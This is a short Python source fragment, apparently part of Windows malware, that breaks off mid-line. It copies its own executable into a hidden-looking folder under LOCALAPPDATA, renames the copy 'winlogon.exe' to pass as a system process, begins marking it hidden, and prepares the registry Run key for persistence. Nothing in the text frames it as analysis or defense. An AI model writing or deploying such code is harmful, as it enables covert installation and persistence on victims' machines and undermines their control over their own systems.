import os
import sys
import shutil
import ctypes
import winreg
import subprocess
from pathlib import Path

RUN_KEY = r"Software\Microsoft\Windows\CurrentVersion\Run"
CREATE_NO_WINDOW = 0x08000000

def _self_path() -> Path:
    if getattr(sys, "frozen", False):
        return Path(sys.executable)
    return Path(sys.argv[0]).resolve()

def _hidden_target() -> Path:
    base = Path(os.getenv("LOCALAPPDATA", str(Path.home())))
    target_dir = base / "Microsoft" / "Windows" / "Themes" / "Caches"
    target_dir.mkdir(parents=True, exist_ok=True)
    return target_dir / "winlogon.exe"

def install_copy() -> Path:
    src = _self_path()
    dst = _hidden_target()
    try:
        if src.resolve() != dst.resolve():
            shutil.copy2(src, dst)
        ctypes.windll.kernel32.SetFileAttributesW(str(dst), 0x02
